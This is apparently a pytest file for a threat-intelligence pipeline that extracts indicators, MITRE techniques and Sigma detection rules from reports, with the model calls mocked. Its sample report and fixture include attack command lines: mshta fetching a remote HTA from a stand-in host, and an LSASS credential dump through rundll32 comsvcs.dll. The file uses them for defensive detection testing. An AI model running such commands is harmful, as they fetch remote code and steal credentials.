"""The analysis pipeline end to end, with the model calls replaced by fixed answers."""

import json

import pytest

from conftest import CORPUS

from modules.pipeline import analysis as pipeline

REPORT = (
    "The actor ran mshta.exe http://evil.example/a.hta to stage a loader, then dumped LSASS "
    "with rundll32.exe comsvcs.dll MiniDump. C2 traffic went to 203.0.113.7."
)

AI_SIGMA = """Below are two Sigma rules
title: Mshta Remote HTA
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\\\mshta.exe'
    CommandLine|contains: 'http'
  condition: selection
"""


@pytest.fixture
def fake_models(monkeypatch):
    analysis = {
        "indicators_of_compromise": {"ips": ["203.0.113.7"], "filenames": ["mshta.exe"]},
        "ttps": [{"mitre_id": "T1218.005", "technique_name": "Mshta", "description": "mshta.exe http://evil.example/a.hta"}],
        "threat_actors": [],
        "tools_or_malware": [],
    }
    monkeypatch.setattr(pipeline, "summarize_threat_report", lambda **kw: "Summary.")
    monkeypatch.setattr(pipeline, "extract_iocs_ttps_gpt", lambda text, **kw: json.dumps(analysis))
    monkeypatch.setattr(pipeline, "generate_more_sigma_rules_from_article", lambda **kw: AI_SIGMA)
    monkeypatch.setattr(pipeline, "convert_sigma_to_siem_queries", lambda **kw: {"splunk": {"query": "index=*"}})
    monkeypatch.setattr(pipeline, "generate_threat_hunting_queries", lambda **kw: {"queries": []})
    monkeypatch.setattr(pipeline, "generate_atomic_tests_from_sigma", lambda **kw: [{"name": "t"}])


def _text_source():
    yield pipeline.event("fetched", 10, "test")
    return pipeline.Source(label="https://example.com/report", text=REPORT)


def test_full_run(fake_models, corpus):
    engine = pipeline.Engine(api_key="sk-test", provider="openai", model=None)
    events = list(pipeline.execute(_text_source(), engine, CORPUS))
    stages = [e["stage"] for e in events]

    assert stages[0] == "fetched" and stages[-1] == "complete"
    assert "error" not in stages
    progress = [e["progress"] for e in events]
    assert progress == sorted(progress), "progress must never go backwards"

    result = events[-1]["data"]
    assert result["threat_summary"] == "Summary."
    assert result["siem_queries"]["splunk"]["query"] == "index=*"
    assert result["siem_queries"]["elastic"]["query"] == ""
    assert "Below are two Sigma rules" not in result["generated_sigma_rules"]
    assert "title: Mshta Remote HTA" in result["generated_sigma_rules"]
    assert result["atomic_tests"] == [{"name": "t"}]
    assert result.get("id"), "the report is saved"


def test_source_error_ends_the_stream():
    def failing():
        yield pipeline.event("fetching", 5, "...")
        raise pipeline.SourceError("Could not read it")

    events = list(pipeline.execute(failing(), pipeline.Engine("k", "openai", None), "unused"))
    assert events[-1] == {"stage": "error", "progress": 0, "message": "Could not read it"}


def test_short_pdf_is_rejected(monkeypatch):
    monkeypatch.setattr(pipeline, "extract_text_from_pdf_bytes", lambda b: "tiny")
    events = list(pipeline.execute(pipeline.acquire_pdf(b"%PDF", "x.pdf"), pipeline.Engine("k", "openai", None), "unused"))
    assert events[-1]["stage"] == "error"
    assert "from PDF (4 chars)" in events[-1]["message"]


def test_parse_ai_sigma_drops_chatter():
    out = pipeline._parse_ai_sigma("title: A\nfoo: 1\nThis rule detects bad\ntitle: B\nbar: 2")
    assert out == "title: A\nfoo: 1\n\ntitle: B\nbar: 2"
    assert pipeline._parse_ai_sigma("Error: quota") == ""


def test_all_routes_registered(client):
    rules = {r.rule for r in client.application.url_map.iter_rules()}
    for path in (
        "/api/analyze/stream", "/api/analyze/pdf/stream", "/api/generate_rule",
        "/api/rules", "/api/rules/<rule_id>", "/api/rules/<rule_id>/download",
        "/api/reports", "/api/reports/<report_id>", "/api/reports/<report_id>/sigma-match",
        "/api/session", "/api/session/usage", "/api/health", "/api/models",
    ):
        assert path in rules, path


def test_parse_ai_sigma_drops_code_fences():
    out = pipeline._parse_ai_sigma("```yaml\ntitle: A\nfoo: 1\n---\ntitle: B\nbar: 2\n```")
    assert "```" not in out and out.startswith("title: A")
